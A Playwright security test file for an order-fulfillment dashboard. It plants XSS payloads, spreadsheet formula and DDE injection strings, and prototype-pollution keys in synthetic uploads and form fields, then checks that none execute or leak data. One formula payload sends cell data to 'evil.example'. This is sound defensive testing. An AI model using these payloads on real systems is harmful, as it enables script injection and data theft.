/* Security test — attacker-controlled data (strix-style: XSS, formula injection, prototype pollution, leaks).
 * Run:  node build.mjs && node tests/security.cjs
 * Synthetic files only. Hostile strings are planted in every text column a user can upload (customer codes and
 * names, depots, item codes, descriptions, item- and customer-master attributes), then every page, theme and tool
 * is opened. A payload that runs sets window.__xss or opens a dialog; any network request is a leak. */
'use strict';
const fs = require('fs'), path = require('path'), os = require('os');
const { chromium } = require('playwright');
const XLSX = require('../vendor/xlsx.full.0.18.5.min.js');
const { make } = require('../tools/make-test-data.cjs');

const ROOT = path.resolve(__dirname, '..'), APP = path.join(ROOT, 'dist/Order_Fulfillment_Dashboard.html');
const TMP = fs.mkdtempSync(path.join(os.tmpdir(), 'of-sec-'));
let fails = 0, n = 0;
const check = (name, ok, detail) => { n++; if (!ok) fails++; console.log((ok ? '  ✓ ' : '  ✗ ') + name + (detail !== undefined && detail !== '' ? ' — ' + detail : '')); };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const MARK = 'window.__xss=(window.__xss||0)+1';
const PAY = [
  '<img src=x onerror="' + MARK + '">',
  '"><svg onload="' + MARK + '">',
  "'><iframe srcdoc=\"<script>parent." + MARK + "<\/script>\">",
  '</textarea><script>' + MARK + '<\/script>',
  'javascript:' + MARK,
  '=HYPERLINK("http://evil.example/?d="&A1,"click")',
  '+cmd|\' /C calc\'!A0',
  '@SUM(1+1)*cmd|\' /C calc\'!A0',
];
const PROTO = ['__proto__', 'constructor', 'prototype', 'toString', 'hasOwnProperty'];

// CSV helpers
function parseCsv(t) { const rows = []; let r = [], c = '', q = false; for (let i = 0; i < t.length; i++) { const ch = t[i];
  if (q) { if (ch === '"') { if (t[i + 1] === '"') { c += '"'; i++; } else q = false; } else c += ch; }
  else if (ch === '"') q = true; else if (ch === ',') { r.push(c); c = ''; } else if (ch === '\n') { r.push(c.replace(/\r$/, '')); rows.push(r); r = []; c = ''; } else c += ch; }
  if (c || r.length) { r.push(c); rows.push(r); } return rows; }
const toCsv = (rows) => rows.map((r) => r.map((v) => { v = v == null ? '' : String(v); return /[",\r\n]/.test(v) ? '"' + v.replace(/"/g, '""') + '"' : v; }).join(',')).join('\r\n');

function poison(file, cols, every) {
  const rows = parseCsv(fs.readFileSync(file, 'utf8').replace(/^﻿/, '')), H = rows[0];
  const idx = cols.map((c) => H.findIndex((h) => h.trim().toLowerCase() === c.toLowerCase())).filter((i) => i >= 0);
  let k = 0; for (let i = 1; i < rows.length; i++) if (i % every === 0) idx.forEach((j, m) => { if (rows[i][j] !== undefined) rows[i][j] = (k % 3 === 2 ? PROTO[k % PROTO.length] : PAY[(k + m) % PAY.length]) + (k % 3 === 1 ? '' : ' ' + rows[i][j]); k++; });
  fs.writeFileSync(file, '﻿' + toCsv(rows)); return idx.length;
}

(async () => {
  console.log('Synthetic data → ' + TMP);
  make(TMP, 6000);
  const CSV = path.join(TMP, 'compiled-data-synthetic.csv'), IM = path.join(TMP, 'item-master-synthetic.csv');
  const CM = path.join(TMP, 'customer-master-synthetic.csv');
  // customer master built from the customer codes in the data (same columns as the user's sample)
  const data = parseCsv(fs.readFileSync(CSV, 'utf8').replace(/^﻿/, '')), bi = data[0].findIndex((h) => h.trim() === 'BP');
  const codes = [...new Set(data.slice(1).map((r) => (r[bi] || '').trim()).filter(Boolean))];
  const CMH = ['Sl', 'Meridian Code', 'LN Customer', 'Customer Name', 'Country', 'ChRegion', 'Channel Region', 'Channel Major', 'Channel Manager (RSM)', 'RSM', 'ASM', 'Sales Rep.', 'City1', 'Area', 'Customer Group', 'Line of Business ', 'Status', 'Item Code', 'Channel - Final', 'Depot', 'Remarks'];
  fs.writeFileSync(CM, toCsv([CMH].concat(codes.map((c, i) => [i + 1, 10001000 + i, c, PAY[i % PAY.length] + ' Trading ' + i, 'Saudi Arabia', 'MES', 'MENA', 'Retail', PAY[(i + 1) % PAY.length], 'RSM', 'ASM', 'Rep', 'Westport', 'West', PAY[(i + 2) % PAY.length], 'Restaurant', 'Active', c, 'Retail', 'Westport', '']))));
  check('hostile strings planted in the compiled data (customer, depot, item code, description, groups)', poison(CSV, ['BP', 'Depot', 'ItemCode', 'Description', 'Sub Group Prd', 'Channel / Depot'], 7) >= 5);
  poison(IM, ['Item Descriptions', 'Quality', 'Product Type', 'Packing Type'], 3);
  // v4.5.1: the reserved names with NOTHING after them, in every key column (the names planted above always carry a code after
  // them, so "customer and item codes named __proto__ / constructor" had never been tried exactly)
  { const EXACT = Object.getOwnPropertyNames(Object.prototype), rows = parseCsv(fs.readFileSync(CSV, 'utf8').replace(/^\uFEFF/, '')), H = rows[0].map((h) => h.trim());
    const cols = ['BP', 'Depot', 'ItemCode', 'Description', 'Frs/Frz', 'FP Size', 'HO Size', 'Ho Size Group', 'Sub Group Prd', 'Channel', 'Channel / Depot'].map((c) => H.indexOf(c)).filter((i) => i >= 0);
    let k = 0, put = 0; for (let i = 1; i < rows.length; i++) if (i % 11 === 0 && i % 7 !== 0) { rows[i][cols[k % cols.length]] = EXACT[k % EXACT.length]; k++; put++; }
    fs.writeFileSync(CSV, '\uFEFF' + toCsv(rows)); check('reserved names with nothing after them planted in the compiled data (' + EXACT.length + ' names in ' + cols.length + ' key columns)', put > 300 && cols.length >= 9 && EXACT.length >= 10, put + ' cells'); }

  const browser = await chromium.launch(process.env.PW_CHROMIUM ? { executablePath: process.env.PW_CHROMIUM } : {});
  const ctx = await browser.newContext({ viewport: { width: 1440, height: 900 }, acceptDownloads: true });
  const p = await ctx.newPage(), errors = [], dialogs = [], requests = [];
  p.on('pageerror', (e) => errors.push(e.message)); p.on('dialog', (d) => { dialogs.push(d.message()); d.dismiss().catch(() => {}); });
  ctx.on('request', (r) => { if (!/^(file|blob|data|about):/.test(r.url())) requests.push(r.url()); });
  await p.addInitScript(() => { window.__TEST__ = true; window.confirm = () => true; try { localStorage.setItem('of_bk_auto', 'false'); } catch (e) {} });
  await p.goto('file://' + APP);
  await p.waitForFunction(() => window.__T && document.getElementById('loading').classList.contains('hidden'), null, { timeout: 60000 });
  await p.click('#tabs [data-page="data"]'); await p.setInputFiles('#fileIn', [CSV, IM, CM]);
  for (let i = 0; i < 6; i++) { const m = await p.waitForSelector('#modalRoot .modal', { timeout: 20000 }).catch(() => null); if (!m) break; await p.click('#modalRoot .modal .btn.pri'); await sleep(500); }
  await sleep(800);
  const loaded = await p.evaluate(() => ({ rows: window.__T.S.rows.length, bp: window.__T.S.rows.filter((r) => /onerror|__proto__|HYPERLINK/.test(r.bp || '')).length, cm: !!window.__T.S.cm }));
  check('the hostile files load as data (rows with payload customer codes, customer master)', loaded.rows > 1000 && loaded.bp > 10 && loaded.cm, JSON.stringify(loaded));
  const xss = () => p.evaluate(() => window.__xss || 0);

  console.log('\nXSS — every page in every theme');
  const pages = await p.$$eval('#tabs [data-page]', (b) => b.filter((x) => !x.classList.contains('hidden') && x.offsetParent !== null).map((x) => x.getAttribute('data-page')));
  for (const th of ['light', 'abyss', 'dark']) {
    await p.selectOption('#optTheme', th); await sleep(300);
    for (const pg of pages) { await p.click('#tabs [data-page="' + pg + '"]'); await sleep(pg === 'overview' ? 1200 : 600); }
    check('theme ' + th + ': ' + pages.length + ' pages rendered, no payload ran', (await xss()) === 0 && !dialogs.length, 'xss=' + (await xss()) + ' dialogs=' + dialogs.length);
  }
  // v3.0.0 (independent review, finding 9): the Trend Explorer in every grouping, with the hostile SKU, customer and depot text as group labels, in the table, the hidden chart table, the records and the Excel sheets
  await p.click('#tabs [data-page="trendx"]'); await sleep(900);
  const txs = await p.evaluate(async () => { const X = window.__TRX, T2 = window.__T2, wait = (ms) => new Promise((r) => setTimeout(r, ms)), dims = ['p', 'c', 'sku', 's', 'g', 'bp', 'ch', 'rg', 'dp'], o = { views: 0, hostile: 0, injected: 0, sheets: 0 };
    const bad = () => document.querySelectorAll('#page img[onerror], #page svg[onload], #page script, #modalRoot img[onerror], #modalRoot svg[onload], #modalRoot script').length;
    for (const g1 of dims) for (const g2 of ['', g1 === 'bp' ? 'sku' : 'bp']) for (const grain of ['week', 'day']) { X.set({ g1, g2, grain, met: 'a', cmp: 'prev', q: '', pg: 0 }); T2.renderPage(); await wait(120); const M = X.model(); o.views++;
      o.hostile += M.C.groups.filter((g) => /[<>"]/.test(g.label.join(' '))).length; o.injected += bad(); }
    X.set({ g1: 'sku', g2: 'bp', grain: 'week', met: 'a' }); T2.renderPage(); await wait(200); const M = X.model(), h = M.C.groups.filter((g) => /[<>"]/.test(g.label.join(' ')))[0];
    if (h) { X.point(h.key, ''); await wait(500); o.injected += bad(); o.records = !!document.querySelector('#modalRoot .modal'); const c = document.querySelector('#modalRoot [data-close]'); if (c) c.click(); await wait(200); }
    X.sheets().forEach((sh) => { o.sheets++; sh[1].forEach((r) => r.forEach((c) => { if (typeof c === 'string' && /^[=+\-@]/.test(c) && !/^[-+]?[\d.,]+/.test(c) && c.length > 1 && /[(!|]/.test(c)) o.formula = (o.formula || 0) + 1; })); }); return o; });
  check('Trend Explorer in ' + txs.views + ' groupings (' + txs.hostile + ' hostile group labels), a records dialog and ' + txs.sheets + ' Excel sheets: no payload ran, nothing injected', txs.views >= 36 && txs.hostile > 0 && txs.injected === 0 && (await xss()) === 0 && !dialogs.length, 'xss=' + (await xss()) + ' injected=' + txs.injected + ' records dialog ' + txs.records);
  console.log('\nXSS — tools that render names into HTML');
  await p.selectOption('#optTheme', 'abyss'); await p.click('#tabs [data-page="overview"]'); await sleep(1200);
  for (const t of ['brief', 'tree', 'hyp', 'whys', 'pareto', 'matrix', 'bridge', 'levers', 'actions']) { const b = await p.$('[data-anseg="tktab"][data-v="' + t + '"]'); if (b) { await b.click(); await sleep(500); } }
  for (const d of ['ps', 'ch', 'sku', 'dp']) { await p.click('[data-anseg="tktab"][data-v="pareto"]'); await sleep(300); const b = await p.$('[data-anseg="tkdim"][data-v="' + d + '"]'); if (b) { await b.click(); await sleep(400); } }
  check('Boardroom toolkit (all tabs and dimensions): no payload ran', (await xss()) === 0 && !dialogs.length, 'xss=' + (await xss()));
  const drills = await p.$$('.drill'); let opened = 0;
  for (const el of drills.slice(0, 6)) { try { await el.click({ timeout: 2000 }); await sleep(500); const dims = await p.$$('.drmodal [data-drdim]'); for (const d of dims) { await d.click().catch(() => {}); await sleep(250); } opened++; await p.keyboard.press('Escape'); await sleep(250); } catch (e) {} }
  check('drill-down by every dimension (' + opened + ' metrics): no payload ran', opened > 0 && (await xss()) === 0 && !dialogs.length, 'xss=' + (await xss()));
  await p.evaluate(() => { window.__T.S.an.tab = 'ask'; }); await p.click('#tabs [data-page="analyze"]'); await sleep(800);
  const askIn = await p.$('#askQ');
  if (askIn) { for (const q of ['give me highlights for last week in 3 bullets', 'fulfillment by customer', 'shortage by depot in bullets', '<img src=x onerror="' + 'window.__xss=1' + '">']) { await p.fill('#askQ', q); await p.press('#askQ', 'Enter'); await sleep(800); } }
  check('Ask the data (briefs, customer and depot answers, a hostile question): no payload ran', !!askIn && (await xss()) === 0 && !dialogs.length, 'xss=' + (await xss()));
  await p.evaluate(() => { const T = window.__T, T2 = window.__T2, S = T.S, sl = T.slice(), o = T2.xbData(sl), evil = '<img src=x onerror="window.__xss=1">', st = T2.suStore(), x = o.issues.length ? o.D.rc[o.issues[0].i] : null, d = sl.rows[0].d;
    window.__xbEv = { notes: JSON.stringify(st.notes), sales: S.sales, ds: S.datasets.slice() }; (x && x.ol || []).slice(0, 5).forEach((l) => { st.notes[l.o.key] = Object.assign({}, st.notes[l.o.key] || {}, { owner: evil, status: 'open' }); });
    S.datasets = S.datasets.concat([{ id: 'dsEvil', type: 'sales', name: evil, rows: 1, from: d, to: d, kinds: ['sa'], mode: 'snap', asOf: d, asOfHand: 1, loadedAt: new Date().toISOString(), by: evil }]);
    S.sales = S.sales.concat([{ k: 'sa', d: d, p: sl.rows[0].p, c: evil, s: evil, g: evil, sku: evil, desc: evil, dp: evil, ach: evil, cu: evil, cun: evil, rg: evil, sp: '', inv: evil, q: 10, val: 5, qh: null, ds: 'dsEvil' }]); localStorage.setItem('of_pv', '"admin"'); });
  await p.click('#tabs [data-page="brief"]').catch(() => {}); await sleep(900);
  const xbEv = await p.evaluate(() => { const t = document.getElementById('page').innerText; return { owner: /Owner <img src=x onerror/.test(t), file: /<img src=x onerror="window.__xss=1"> \(as of/.test(t) }; });
  check('Executive Brief: a hostile owner, sales file name and sales values are shown as text (no payload ran)', (await xss()) === 0 && !dialogs.length && xbEv.file, 'xss=' + (await xss()) + ' ' + JSON.stringify(xbEv));
  await p.evaluate(() => { const T = window.__T, S = T.S, st = window.__T2.suStore(), k = window.__xbEv; Object.keys(st.notes).forEach((n) => { delete st.notes[n]; }); Object.assign(st.notes, JSON.parse(k.notes)); S.sales = k.sales; S.datasets = k.ds; window.__T2.setAsOf(null); localStorage.removeItem('of_pv'); });
  // v2.7.0: the node card prints customers, SKUs and item descriptions from the file — the hostile ones stay text in every list, line and in Excel
  await p.evaluate(() => { const S = window.__T.S, evil = '<img src=x onerror="window.__xss=(window.__xss||0)+1">'; window.__fdnEv = S.rows.filter((r) => r.k === 'f' || r.k === 'a').slice(0, 400).map((r) => [r, r.desc, r.sku]); window.__fdnEv.forEach((x, i) => { x[0].desc = evil + ' desc'; if (i % 2) x[0].sku = '"><svg onload="window.__xss=1">'; }); window.__T2.rebuildIndex && window.__T2.rebuildIndex(); document.querySelector('#tabs [data-page="rca"]').click(); });
  await sleep(2000);
  const fdnEv = await p.evaluate(async () => { const w = (ms) => new Promise((r) => setTimeout(r, ms)), out = []; for (const id of ['all', 'side:short', 'side:over']) { const n = document.querySelector('.fd [data-fdn="' + id + '"]'); if (n) { n.click(); await w(400); const P = document.getElementById('fdnPanel'); out.push({ id, open: P && !P.hidden, txt: /<img src=x onerror|<svg onload/.test(P ? P.innerText : ''), tags: P ? P.querySelectorAll('img, svg, iframe, script').length : -1 }); } } window.__T2.fdnClose(false); return out; });
  check('the 360° node card: hostile customer, SKU and item-description text is shown as text in its lists and lines, no payload ran', fdnEv.length === 3 && fdnEv.every((x) => x.open && x.tags === 0) && fdnEv.some((x) => x.txt) && (await xss()) === 0 && !dialogs.length, 'xss=' + (await xss()) + ' ' + JSON.stringify(fdnEv));
  await p.evaluate(() => { (window.__fdnEv || []).forEach((x) => { x[0].desc = x[1]; x[0].sku = x[2]; }); window.__T2.rebuildIndex && window.__T2.rebuildIndex(); });
  await p.click('#tabs [data-page="overview"]'); await sleep(800); await p.click('[data-anseg="tktab"][data-v="whys"]').catch(() => {}); await sleep(500);
  const wy = await p.$('.cc-tk .wy-root textarea'); if (wy) { await wy.fill('</textarea><svg onload="window.__xss=1">'); await p.click('[data-anseg="tktab"][data-v="tree"]'); await sleep(300); await p.click('[data-anseg="tktab"][data-v="whys"]'); await sleep(400); }
  await p.click('[data-anseg="tktab"][data-v="actions"]').catch(() => {}); await sleep(400);
  const ow = await p.$('.cc-tk input[data-sw="owner"]'); if (ow) { await ow.fill('"><img src=x onerror="window.__xss=1">'); await ow.dispatchEvent('change'); await p.click('[data-anseg="tktab"][data-v="tree"]'); await sleep(300); await p.click('[data-anseg="tktab"][data-v="actions"]'); await sleep(400); }
  check('five whys and action owners: hostile text stays text after re-render', !!wy && !!ow && (await xss()) === 0 && !dialogs.length, 'xss=' + (await xss()));
  const shot = await p.$('#btnShot, [data-shotpick]'); await p.evaluate(() => window.__T2 && window.__T2.openShotPick && window.__T2.openShotPick()); await sleep(600); await p.keyboard.press('Escape'); await sleep(200);
  check('screenshot picker lists exhibits without running a payload', (await xss()) === 0 && !dialogs.length);


  console.log('\nCustomer health (v4.6.0)');
  { // the hostile customer codes of the workbook and the hostile names of the customer master reach the findings, the evidence and the card
    await p.click('#tabs [data-page="overview"]'); await sleep(400); await p.click('#tabs [data-page="data"]'); await sleep(1000);
    await p.evaluate(() => { const c = document.querySelector('#mcCard [data-mctab="health"]'); if (c) c.click(); }); await sleep(700); /* the Data page's own group is left as it is: later sections read other cards */
    const HOST = /onerror|onload|<script|javascript:|HYPERLINK|cmd\|/i;
    const hh = await p.evaluate((re) => { const R = new RegExp(re, 'i'), tab = document.getElementById('cmhTab'); if (!tab) return null; const D = window.__CMH.data(); window.__CMH.ui.n = 400;
      return { issues: D.issues.length, hostile: D.issues.filter((o) => R.test((o.codes || [o.code]).join(' ') + ' ' + o.prob + ' ' + o.fix)).length, inj: tab.querySelectorAll('img,svg,script,iframe').length }; }, HOST.source);
    await p.evaluate(() => { document.querySelector('#mcCard [data-mctab="health"]').click(); }); await sleep(900);
    const shown = await p.evaluate((re) => { const R = new RegExp(re, 'i'), tab = document.getElementById('cmhTab'); return { rows: tab.querySelectorAll('tr[data-cmhk]').length, text: [...tab.querySelectorAll('tr[data-cmhk]')].filter((t) => R.test(t.innerText)).length, inj: tab.querySelectorAll('img,svg,script,iframe').length }; }, HOST.source);
    check('Customer health: findings on hostile customer codes and names are shown as text, nothing injected, no payload ran', hh && hh.hostile > 0 && shown.text > 0 && shown.inj === 0 && (await xss()) === 0 && !dialogs.length, JSON.stringify({ hh, shown }));
    const hc = await p.evaluate((re) => { const R = new RegExp(re, 'i'), b = [...document.querySelectorAll('#cmhTab [data-cmho]')].find((x) => R.test(x.getAttribute('data-cmho'))); if (!b) return null; b.click(); return b.getAttribute('data-cmho'); }, HOST.source); await sleep(800);
    const card = await p.evaluate(() => { const m = document.querySelector('#modalRoot .modal'); return m ? { inj: m.querySelectorAll('.mbody img,.mbody svg,.mbody script,.mbody iframe').length, title: m.querySelector('h3').textContent.slice(0, 40) } : null; });
    check('the customer card of a hostile code: its title, master record, lines and findings as text, no payload ran', hc !== null && card && card.inj === 0 && (await xss()) === 0 && !dialogs.length, JSON.stringify(card));
    await p.keyboard.press('Escape'); await sleep(300);
    // a sure fix applied and a finding hidden on a hostile code: the rules are plain entries, Object.prototype untouched; then taken away again
    const before = await p.evaluate(() => JSON.stringify(window.__T.S.mclean || null));
    const ap = await p.evaluate((re) => { const R = new RegExp(re, 'i'), D = window.__CMH.data(), o = D.issues.find((x) => x.fix && R.test((x.codes || [x.code]).join(' '))), h = D.issues.find((x) => x !== o && R.test((x.codes || [x.code]).join(' '))); if (o) window.__CMH.apply([o.key]); return { a: o ? o.key.slice(0, 30) : null, h: h ? h.key : null }; }, HOST.source); await sleep(2200);
    if (ap.h) { await p.evaluate((k) => { const b = document.querySelector('#cmhTab [data-cmhs="' + CSS.escape(k) + '"]'); if (b) b.click(); }, ap.h); await sleep(2200); }
    const st = await p.evaluate(() => { const m = window.__T.S.mclean || {}, sk = m.chskip || {}; return { skip: Object.keys(sk).length, plain: Object.getPrototypeOf(sk) === Object.prototype, own: Object.keys(Object.prototype).length, pol: ({}).polluted !== undefined }; });
    check('a fix applied and a finding hidden on a hostile code: plain entries, Object.prototype untouched, no payload ran', !!ap.a && st.plain && st.own === 0 && !st.pol && (await xss()) === 0 && !dialogs.length, JSON.stringify(ap) + ' ' + JSON.stringify(st));
    await p.evaluate((b) => { window.__T.S.mclean = JSON.parse(b); window.__CMH.changed(); const c = document.querySelector('#mcCard [data-mctab="codes"]'); if (c) c.click(); }, before); await sleep(300); }

  console.log('\nCopy for email and a new customer master (v4.6.1)');
  { // a customer master whose columns the dashboard does not know, named one in "Match the columns", with hostile names and
    // attributes in a UTF-8 CSV without a byte-order mark: its review shows them as text; Skip changes nothing
    const ODD = path.join(TMP, 'odd-master.csv'); fs.writeFileSync(ODD, toCsv([['Cust', 'Cust Description', 'Segment']].concat(codes.slice(0, 12).map((c, i) => [c, PAY[i % PAY.length] + ' Trading ' + i, PAY[(i + 3) % PAY.length] + ' مؤسسة']))));
    const cm0 = await p.evaluate(() => JSON.stringify(window.__T.S.cm.items.slice(0, 50)) + window.__T.S.cm.items.length);
    await p.click('#tabs [data-page="data"]'); await sleep(600); await p.setInputFiles('#fileIn', ODD); await p.waitForSelector('#modalRoot .modal', { timeout: 20000 });
    await p.selectOption('#gKind', 'cm'); await sleep(300); await p.selectOption('#modalRoot [data-fk="code"]', '0'); await p.selectOption('#modalRoot [data-fk="name"]', '1'); await p.click('#modalRoot .modal .btn.pri'); await sleep(1000);
    const rv = await p.evaluate(() => { const m = document.querySelector('#modalRoot .modal'); return m ? { t: m.querySelector('h3').textContent, inj: m.querySelectorAll('.mbody img,.mbody svg,.mbody script,.mbody iframe').length, shown: /onerror|<svg|<script|javascript:/.test(m.querySelector('.mbody').textContent), arab: /مؤسسة/.test(m.querySelector('.mbody').textContent) } : null; });
    check('a customer master named in "Match the columns": its review shows hostile names and attributes as text, no payload ran', rv && rv.t === 'Customer master — names and attributes' && rv.inj === 0 && rv.shown && rv.arab && (await xss()) === 0 && !dialogs.length, JSON.stringify(rv));
    await p.click('#modalRoot .modal .mfoot .btn'); await sleep(600); /* Skip */
    check('Skip leaves the customer master as it was', (await p.evaluate(() => JSON.stringify(window.__T.S.cm.items.slice(0, 50)) + window.__T.S.cm.items.length)) === cm0);
    // Copy for email on the hostile data, where the copy is refused: the context may read the clipboard only, so the write is
    // refused (as Firefox and Safari refuse it after the click's moment; a full Chrome copies on its own) and the "Copy the
    // email" window opens with the finished email in it — every picture an image of the email itself, no handler, nothing runs
    await ctx.grantPermissions(['clipboard-read']);
    await p.click('#tabs [data-page="overview"]'); await sleep(900); await p.click('#btnEmail'); await p.waitForSelector('#modalRoot .ebmodal', { timeout: 20000 }); await sleep(1500);
    await p.locator('#modalRoot .modal .mfoot .btn', { hasText: 'Copy for email' }).click(); await sleep(8000); await p.waitForSelector('#ebCopyLayer', { timeout: 120000 }).catch(() => null);
    const inBox = () => p.evaluate(() => { const l = document.getElementById('ebCopyLayer'), box = l && l.querySelector('#ebCopyBox'); if (!box) return null; return { imgs: box.querySelectorAll('img').length, other: [...box.querySelectorAll('img')].filter((i) => i.hasAttribute('src') && !/^data:image\//.test(i.getAttribute('src'))).length, inj: box.querySelectorAll('svg,script,iframe,object,embed').length, on: [...box.querySelectorAll('*')].some((e) => [...e.attributes].some((a) => /^on/i.test(a.name))), text: box.textContent.length }; });
    const cw = await inBox();
    check('Copy for email on hostile data, where the copy is refused: the "Copy the email" window holds the email, nothing injected, no payload ran', cw && cw.imgs >= 2 && cw.other === 0 && cw.inj === 0 && !cw.on && cw.text > 100 && (await xss()) === 0 && !dialogs.length, JSON.stringify(cw));
    await p.evaluate((h) => { const l = document.getElementById('ebCopyLayer'); if (l) l._close(); window.__EBCLIP.manual(h, 'x', null); }, PAY.join(' <p>x</p> ')); await sleep(900);
    const cw2 = await inBox();
    check('the same window given every payload as HTML: no handler, no script, frame or svg, no outside picture, nothing ran', cw2 && cw2.other === 0 && cw2.inj === 0 && !cw2.on && (await xss()) === 0 && !dialogs.length, JSON.stringify(cw2));
    await p.evaluate(() => { const l = document.getElementById('ebCopyLayer'); if (l) l._close(); }); await p.keyboard.press('Escape'); await sleep(500); await ctx.clearPermissions();
    await p.click('#tabs [data-page="data"]'); await sleep(800); }

  console.log('\nTray weights (v4.5.0)');
  { // with the item master loaded the item codes of this data are clean, so hostile codes are planted on Consumer Pack lines for this section and taken off at its end
    const EV1 = '<img src=x onerror="' + MARK + '">';
    await p.evaluate((ev) => { const S = window.__T.S; window.__twEv = S.rows.filter((r) => (r.k === 'f' || r.k === 'a') && r.c === 'Consumer Pack').slice(0, 90).map((r) => [r, r.sku]); window.__twEv.forEach((x, i) => { x[0].sku = i % 3 === 0 ? ev : i % 3 === 1 ? '"><svg onload="window.__xss=(window.__xss||0)+1"> ' + x[1] : '__proto__ ' + x[1]; }); window.__T2.rebuildIndex(); }, EV1);
    const openTw = async () => { await p.click('#tabs [data-page="overview"]'); await sleep(500); await p.click('#tabs [data-page="data"]'); await sleep(1000); await p.evaluate(() => { const c = document.querySelector('#mcCard [data-mctab="tray"]'); if (c) c.click(); }); await sleep(700); };
    await openTw();
    const HOST = /onerror|onload|<script|javascript:|HYPERLINK|cmd\|/i;
    const tw = await p.evaluate((re) => { const R = new RegExp(re, 'i'), tab = document.getElementById('twTab'), rows = tab ? [...tab.querySelectorAll('tr[data-twr]')] : []; return { rows: rows.length, code: rows.filter((t) => R.test(t.getAttribute('data-twr'))).length, text: rows.filter((t) => R.test(t.textContent)).length, proto: rows.filter((t) => /^__proto__ /i.test(t.getAttribute('data-twr'))).length, inj: tab ? tab.querySelectorAll('img,svg,script,iframe').length : -1 }; }, HOST.source);
    check('Tray weights tab: hostile item codes and descriptions are shown as text, nothing injected, no payload ran', tw.rows > 5 && tw.code >= 2 && tw.proto >= 1 && tw.text >= tw.code && tw.inj === 0 && (await xss()) === 0 && !dialogs.length, JSON.stringify(tw));
    // a weight typed beside a hostile code, hostile and __proto__ lines pasted, then saved
    const hc = await p.evaluate((re) => { const R = new RegExp(re, 'i'), r = [...document.querySelectorAll('#twTab tr[data-twr]')].find((t) => R.test(t.getAttribute('data-twr'))); if (!r) return null; const i = r.querySelector('[data-twg]'); i.value = '400'; i.dispatchEvent(new Event('input', { bubbles: true })); const q = [...document.querySelectorAll('#twTab tr[data-twr]')].find((t) => /^__proto__ /i.test(t.getAttribute('data-twr'))); if (q) { const j = q.querySelector('[data-twg]'); j.value = '0.45 kg'; j.dispatchEvent(new Event('input', { bubbles: true })); } return r.getAttribute('data-twr'); }, HOST.source);
    await p.evaluate((PAY) => { document.querySelector('#twTab details.mcl-bulk').open = true; document.getElementById('twBulk').value = PAY.map((x) => x + '\t380').concat(['__proto__\t400', 'constructor\t400', 'toString, 400', 'hasOwnProperty 400']).join('\n'); document.getElementById('twBulkAdd').click(); }, PAY); await sleep(700);
    const msg = await p.evaluate(() => ({ t: document.getElementById('twBulkMsg').textContent.slice(0, 40), inj: document.querySelectorAll('#twTab img,#twTab svg,#twTab script,#twTab iframe').length }));
    await p.evaluate(() => { const s = document.getElementById('twSave'); if (s && !s.disabled) s.click(); }); await sleep(2200);
    const st = await p.evaluate(() => { const t = window.__T.S.mclean && window.__T.S.mclean.tray, ks = t ? Object.keys(t) : []; return { keys: ks.length, hostile: ks.filter((k) => /ONERROR|ONLOAD/.test(k)).length, own: Object.keys(Object.prototype).length, pol: ({}).polluted !== undefined, plain: !!t && Object.getPrototypeOf(t) === Object.prototype, low: ks.filter((k) => /^(__proto__|constructor|prototype)$/.test(k)).length }; });
    check('a weight saved beside a hostile code, hostile and __proto__ lines pasted: the answer is text, the rules are plain entries under the codes as text, Object.prototype untouched', hc !== null && st.keys >= 2 && st.hostile >= 1 && st.own === 0 && !st.pol && st.plain && st.low === 0 && msg.inj === 0 && (await xss()) === 0 && !dialogs.length, JSON.stringify(st) + ' · ' + msg.t);
    await p.click('#tabs [data-page="skus"]'); await sleep(1200); const sk = await p.evaluate(() => ({ set: window.__TRAY.rows().filter((r) => r._src === 'set').length, inj: document.querySelectorAll('#trPanel img,#trPanel svg,#trPanel script').length }));
    await p.click('#tabs [data-page="cp360"]'); await sleep(1200); const un = await p.evaluate(() => { const on = document.querySelector('.cpf-unit [aria-checked="true"]'), u = document.querySelector('[data-cpfu="tray"]'); const was = on ? on.getAttribute('data-cpfu') : null; if (u) u.click(); return was; }); await sleep(1200);
    check('the SKUs page and 360 Consumer Pack in Trays read those weights: no payload ran', sk.set >= 2 && sk.inj === 0 && (await xss()) === 0 && !dialogs.length, sk.set + ' SKUs on my grams');
    if (un && un !== 'tray') { await p.evaluate((u) => { const b = document.querySelector('[data-cpfu="' + u + '"]'); if (b) b.click(); }, un); await sleep(600); }
    // take the weights away again through the tool, then the planted codes: the rest of this run reads the data as before
    await openTw(); await p.evaluate(() => { const f = document.querySelector('#twTab [data-twf="set"]'); if (f) f.click(); }); await sleep(600);
    await p.evaluate(() => { document.querySelectorAll('#twTab [data-twg]').forEach((i) => { i.value = ''; i.dispatchEvent(new Event('input', { bubbles: true })); }); const s = document.getElementById('twSave'); if (s && !s.disabled) s.click(); }); await sleep(2200);
    const left = await p.evaluate(() => { const f = document.querySelector('#twTab [data-twf="all"]'); if (f) f.click(); const n = Object.keys(window.__TW.state()).length; (window.__twEv || []).forEach((x) => { x[0].sku = x[1]; }); window.__twEv = null; window.__T2.rebuildIndex(); return n; });
    check('emptying the boxes takes every one of those weights away again', left === 0 && (await xss()) === 0 && !dialogs.length, left + ' left'); }

  console.log('\nStrix round 2 — Fulfillment 360°: stand-up, manual orders, deck, line figures, restore');
  await p.selectOption('#optTheme', 'light'); await sleep(300);
  await p.evaluate(() => { localStorage.setItem('of_rc_view', '"lines"'); localStorage.removeItem('of_dk_cfg'); }); await p.click('#tabs [data-page="rca"]'); await sleep(1500);
  const H2 = '"><img src=x onerror="window.__xss=1">';
  const hasSu = !!(await p.$('#suText'));
  if (hasSu) {
    for (const k of ['reason', 'priority', 'team', 'sync', 'blockers']) await p.fill('[data-suf="' + k + '"]', H2 + ' ' + k);
    await p.evaluate(() => document.querySelector('#suSave').click()); await sleep(900);
    await p.evaluate(() => document.querySelector('#suAddBtn').click()); await sleep(200);
    for (const [k, v] of [['cust', '=HYPERLINK("http://evil.example/?d="&A1,"x")' + H2], ['s', '<svg onload="window.__xss=1">'], ['fp', H2], ['sku', '@SUM(1+1)*cmd|\' /C calc\'!A0'], ['note', '</td><script>window.__xss=1<\/script>'], ['action', H2], ['owner', '__proto__']]) await p.fill('[data-sua="' + k + '"]', v);
    await p.fill('[data-sua="ord"]', '1e309'); await p.evaluate(() => document.querySelector('#suAddSave').click()); await sleep(600);
  }
  const su_inf = await p.evaluate(() => (window.__T.S.standup && window.__T.S.standup.manual.length) || 0);
  if (hasSu) { await p.fill('[data-sua="ord"]', '500'); await p.fill('[data-sua="ful"]', '9999'); await p.evaluate(() => document.querySelector('#suAddSave').click()); await sleep(1000); }
